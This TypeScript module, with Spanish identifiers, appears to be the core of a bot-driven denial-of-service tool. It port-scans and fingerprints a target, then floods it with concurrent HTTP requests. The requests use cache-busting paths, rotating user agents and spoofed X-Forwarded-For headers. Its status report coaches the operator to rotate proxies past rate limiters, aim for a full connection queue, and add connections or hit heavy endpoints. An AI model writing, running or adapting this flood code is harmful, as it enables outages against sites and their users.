import net from 'node:net';
import { URL } from 'node:url';
import { Agent as HttpsAgent, request as httpsReq } from 'node:https';
import { Agent as HttpAgent, request as httpReq } from 'node:http';

export const PUERTOS = [80, 443, 8080, 8443, 3000, 5000, 8000, 8888, 22, 21,
    3306, 5432, 6379, 27017, 9200, 2083, 2087, 25565];

const UAS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Mobile/15E148 Safari/604.1',
    'curl/8.5.0',
];

export interface Objetivo { host: string; puerto: number; tls: boolean; ruta: string; }

export interface Stats {
    total: number; ok: number; bad: number; r429: number; err: number;
    to: number; ref: number; otro: number; inicio: number;
}

export const statsVacias = (): Stats => ({
    total: 0, ok: 0, bad: 0, r429: 0, err: 0, to: 0, ref: 0, otro: 0, inicio: Date.now(),
});

const ipFalsa = () =>
    `${1 + Math.floor(Math.random() * 223)}.${Math.floor(Math.random() * 256)}.${Math.floor(Math.random() * 256)}.${1 + Math.floor(Math.random() * 254)}`;

export function normalizar(entrada: string): Objetivo | null {
    try {
        const conEsquema = /^https?:\/\//i.test(entrada) ? entrada : `https://${entrada}`;
        const u = new URL(conEsquema);
        if (!u.hostname) return null;
        const tls = u.protocol === 'https:';
        return {
            host: u.hostname,
            puerto: Number(u.port) || (tls ? 443 : 80),
            tls,
            ruta: u.pathname && u.pathname !== '/' ? u.pathname : '/',
        };
    } catch {
        return null;
    }
}

export function escanear(host: string, puertos: number[] = PUERTOS, timeout = 1500, conc = 100): Promise<number[]> {
    return new Promise((resolve) => {
        const abiertos: number[] = [];
        let i = 0, activos = 0, terminados = 0;
        if (!puertos.length) return resolve([]);

        const siguiente = () => {
            while (activos < conc && i < puertos.length) {
                const puerto = puertos[i++];
                activos++;
                const s = net.connect({ host, port: puerto });
                let hecho = false;
                const cerrar = (ok: boolean) => {
                    if (hecho) return;
                    hecho = true;
                    activos--; terminados++;
                    s.destroy();
                    if (ok) abiertos.push(puerto);
                    if (terminados === puertos.length) resolve(abiertos.sort((a, b) => a - b));
                    else siguiente();
                };
                s.setTimeout(timeout, () => cerrar(false));
                s.once('connect', () => cerrar(true));
                s.once('error', () => cerrar(false));
            }
        };
        siguiente();
    });
}

export function huella(host: string, puerto: number): Promise<{ puerto: number; server: string; title: string; tipo: string }> {
    return new Promise((resolve) => {
        const dato = { puerto, server: '', title: '', tipo: '?' };
        const tls = puerto === 443 || puerto === 8443 || puerto === 2083 || puerto === 2087;
        const req = (tls ? httpsReq : httpReq)({
            host, port: puerto, path: '/', method: 'GET', timeout: 4000,
            rejectUnauthorized: false, servername: host,
            headers: { 'User-Agent': UAS[3], Connection: 'close' },
        }, (res) => {
            let cuerpo = '';
            dato.server = String(res.headers.server || '');
            res.setEncoding('utf8');
            res.on('data', (c) => { if (cuerpo.length < 4096) cuerpo += c; });
            res.on('end', () => {
                const t = /<title>([^<]{1,60})<\/title>/i.exec(cuerpo);
                if (t) dato.title = t[1].trim();
                const s = dato.server.toLowerCase();
                if (s.includes('cloudflare')) dato.tipo = 'cloudflare';
                else if (s.includes('nginx') || s.includes('apache') || s.includes('litespeed')) dato.tipo = 'web';
                else if (s.includes('openssh')) dato.tipo = 'ssh';
                resolve(dato);
            });
        });
        req.on('timeout', () => { req.destroy(); resolve(dato); });
        req.on('error', () => resolve(dato));
        req.end();
    });
}

function cabeceras(host: string): Record<string, string> {
    const falso = ipFalsa();
    return {
        Host: host,
        'User-Agent': UAS[Math.floor(Math.random() * UAS.length)],
        Accept: Math.random() < 0.5 ? '*/*' : 'application/json',
        'Accept-Language': 'es-MX,es;q=0.9,en;q=0.8',
        'Accept-Encoding': 'identity',
        Referer: 'https://www.google.com/',
        'Cache-Control': 'no-cache',
        'X-Forwarded-For': falso,
        'X-Real-IP': falso,
    };
}

const esperar = (ms: number) => new Promise((r) => setTimeout(r, ms));

export async function flood(o: Objetivo, opciones: {
    conns: number; duracionMs: number; timeout?: number;
    stats?: Stats; signal?: AbortSignal; onTick?: (s: Stats) => void;
}): Promise<Stats> {
    const stats = opciones.stats || statsVacias();
    const timeout = opciones.timeout ?? 10000;
    const fin = Date.now() + opciones.duracionMs;
    const agente = o.tls
        ? new HttpsAgent({ keepAlive: true, maxSockets: opciones.conns, rejectUnauthorized: false })
        : new HttpAgent({ keepAlive: true, maxSockets: opciones.conns });

    const peticion = () => new Promise<void>((resolve) => {
        let cerrado = false;
        const cerrar = () => { if (!cerrado) { cerrado = true; resolve(); } };
        const ruta = `${o.ruta}${o.ruta.includes('?') ? '&' : '?'}_=${Math.random().toString(36).slice(2)}`;

        const req = (o.tls ? httpsReq : httpReq)({
            host: o.host, port: o.puerto, path: ruta, method: 'GET',
            headers: cabeceras(o.host), agent: agente, timeout,
            servername: o.host, rejectUnauthorized: false,
        }, (res) => {
            const code = res.statusCode || 0;
            stats.total++;
            if (code === 429) stats.r429++;
            else if (code < 400) stats.ok++;
            else stats.bad++;
            res.resume();
            res.on('end', cerrar);
            res.on('error', cerrar);
        });

        req.on('timeout', () => { stats.total++; stats.err++; stats.to++; req.destroy(); cerrar(); });
        req.on('error', (e: any) => {
            stats.total++; stats.err++;
            if (e?.code === 'ECONNREFUSED') stats.ref++; else stats.otro++;
            cerrar();
        });
        req.end();
    });

    const obrero = async () => {
        while (Date.now() < fin && !opciones.signal?.aborted) await peticion();
    };

    const tareas: Promise<void>[] = [];
    for (let i = 0; i < opciones.conns; i++) tareas.push(obrero());

    while (Date.now() < fin && !opciones.signal?.aborted) {
        if (opciones.onTick) opciones.onTick(stats);
        await esperar(4000);
    }
    await Promise.all(tareas);
    agente.destroy();
    return stats;
}

export function informe(s: Stats, duracionMs: number): string {
    const seg = Math.max((Date.now() - s.inicio) / 1000, 1);
    const lineas = [
        `📊 *Peticiones:* ${s.total}  (\`${(s.total / seg).toFixed(0)}/s\`)`,
        `✅ *Correctas:* ${s.ok}   ⏳ *Limitadas (429):* ${s.r429}`,
        `⚠️ *Errores:* ${s.err}   · timeout ${s.to} · refused ${s.ref} · otros ${s.otro}`,
        `🕒 *Duración:* ${Math.round(duracionMs / 1000)} s`,
    ];
    if (s.total > 0) {
        if (s.r429 / s.total > 0.5) lineas.push('🚦 El limitador manda: hace falta rotar IPs (proxies).');
        else if (s.ref / s.total > 0.15) lineas.push('🔥 Cola de conexiones llena: eso es lo que buscas.');
        else if (s.ok / s.total > 0.9) lineas.push('😴 Aguanta bien: sube conexiones o usa endpoints pesados.');
    }
    return lineas.join('\n');
}
